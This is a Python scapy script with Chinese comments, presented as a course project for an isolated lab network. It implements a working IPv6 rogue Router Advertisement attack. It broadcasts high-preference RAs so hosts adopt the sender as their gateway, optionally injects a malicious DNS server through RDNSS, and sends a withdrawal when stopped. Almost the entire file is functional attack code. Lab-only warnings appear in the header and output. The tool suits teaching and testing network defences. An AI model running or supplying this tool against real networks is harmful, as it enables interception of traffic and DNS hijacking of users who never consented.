#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
rogue_ra.py — IPv6 Rogue Router Advertisement 發送器(課程專題 / 隔離實驗網段專用)

參數預設讀自 lab.conf,所以展示時直接 `sudo python3 rogue_ra.py` 即可;
需要臨時覆蓋再加命令列參數(見 -h)。停止(Ctrl-C)會自動送撤回 RA,受害者立即恢復。
RA 來源位址預設自動用「攻擊者自己的 link-local」(從介面 MAC 推算),可用 --src 覆蓋。

安全規範:只在對外隔離的實驗網段、對自己的 VM 執行;不得用於真實網路。
需求:Linux + Python3 + scapy
"""
import argparse
import configparser
import ipaddress
import os
import sys
import time

try:
    from scapy.all import (
        get_if_hwaddr, sendp, Ether, IPv6,
        ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, ICMPv6NDOptPrefixInfo,
        ICMPv6NDOptMTU, ICMPv6NDOptRDNSS,
    )
except ImportError:
    sys.exit("找不到 scapy,請先安裝:sudo apt install -y python3-scapy")

DEFAULTS = {
    "interface": "enp0s8", "prefix": "2001:db8:1::", "plen": "64",
    "lifetime": "1800", "interval": "5", "rdnss": "",
}


def load_config():
    """依序尋找 lab.conf:當前目錄 → 腳本同層 → ../configs/。"""
    cfg = dict(DEFAULTS)
    here = os.path.dirname(os.path.abspath(__file__))
    for path in (os.path.join(os.getcwd(), "lab.conf"),
                 os.path.join(here, "lab.conf"),
                 os.path.join(here, "..", "configs", "lab.conf")):
        if os.path.isfile(path):
            p = configparser.ConfigParser()
            p.read(path)
            if p.has_section("lab"):
                for k in DEFAULTS:
                    if p.has_option("lab", k):
                        cfg[k] = p.get("lab", k)
            cfg["_path"] = path
            break
    return cfg


def linklocal_from_mac(mac):
    """由 MAC 以 EUI-64 推算 fe80::/64 link-local 位址。"""
    b = [int(x, 16) for x in mac.split(":")]
    b[0] ^= 0x02  # 翻轉 U/L bit
    eui = bytes(b[0:3] + [0xff, 0xfe] + b[3:6])
    return str(ipaddress.IPv6Address((0xfe80 << 112) | int.from_bytes(eui, "big")))


def build_ra(iface, src_mac, src_ip, prefix, plen, lifetime, rdnss):
    """lifetime>0 宣告自己為路由器;lifetime=0 為撤回。"""
    pkt = Ether(src=src_mac, dst="33:33:00:00:00:01")
    pkt /= IPv6(src=src_ip, dst="ff02::1")
    pkt /= ICMPv6ND_RA(routerlifetime=lifetime, prf=1, M=0, O=0)  # prf=1 High
    pkt /= ICMPv6NDOptSrcLLAddr(lladdr=src_mac)
    pkt /= ICMPv6NDOptMTU(mtu=1500)
    pkt /= ICMPv6NDOptPrefixInfo(prefix=prefix, prefixlen=plen, L=1, A=1,
                                 validlifetime=lifetime, preferredlifetime=lifetime)
    if rdnss:
        pkt /= ICMPv6NDOptRDNSS(dns=[rdnss], lifetime=lifetime)
    return pkt


def main():
    cfg = load_config()
    ap = argparse.ArgumentParser(description="IPv6 Rogue RA 發送器(隔離實驗網段專用)")
    ap.add_argument("-i", "--iface", default=cfg["interface"])
    ap.add_argument("--prefix", default=cfg["prefix"])
    ap.add_argument("--plen", type=int, default=int(cfg["plen"]))
    ap.add_argument("--lifetime", type=int, default=int(cfg["lifetime"]))
    ap.add_argument("--interval", type=float, default=float(cfg["interval"]))
    ap.add_argument("--rdnss", default=cfg["rdnss"], help="惡意 DNS 位址;空字串代表不送")
    ap.add_argument("--no-rdnss", action="store_true", help="這次只搶閘道、不送 RDNSS")
    ap.add_argument("--src", default=None, help="RA 來源位址(預設自動用攻擊者的 link-local)")
    args = ap.parse_args()

    rdnss = None if args.no_rdnss or not args.rdnss else args.rdnss
    src_mac = get_if_hwaddr(args.iface)
    ra_src = args.src or linklocal_from_mac(src_mac)
    ra = build_ra(args.iface, src_mac, ra_src, args.prefix, args.plen, args.lifetime, rdnss)

    print(f"[*] 設定檔:{cfg.get('_path', '(未找到,用內建預設)')}")
    print(f"[*] 介面 {args.iface}  來源 MAC {src_mac}")
    print(f"[*] RA 來源位址(偽裝閘道) {ra_src}")
    print(f"[*] 字首 {args.prefix}/{args.plen}  lifetime {args.lifetime}s"
          + (f"  RDNSS {rdnss}" if rdnss else "  (不送 RDNSS)"))
    print(f"[*] 每 {args.interval}s 送一次,Ctrl-C 停止(自動撤回)。僅限隔離實驗網段!")
    n = 0
    try:
        while True:
            sendp(ra, iface=args.iface, verbose=False)
            n += 1
            print(f"\r[+] 已送出 {n} 個 RA", end="", flush=True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] 送出撤回 RA (lifetime=0)…")
        withdraw = build_ra(args.iface, src_mac, ra_src, args.prefix, args.plen, 0, rdnss)
        for _ in range(3):
            sendp(withdraw, iface=args.iface, verbose=False)
            time.sleep(0.5)
        print("[*] 已撤回,停止。")


if __name__ == "__main__":
    main()
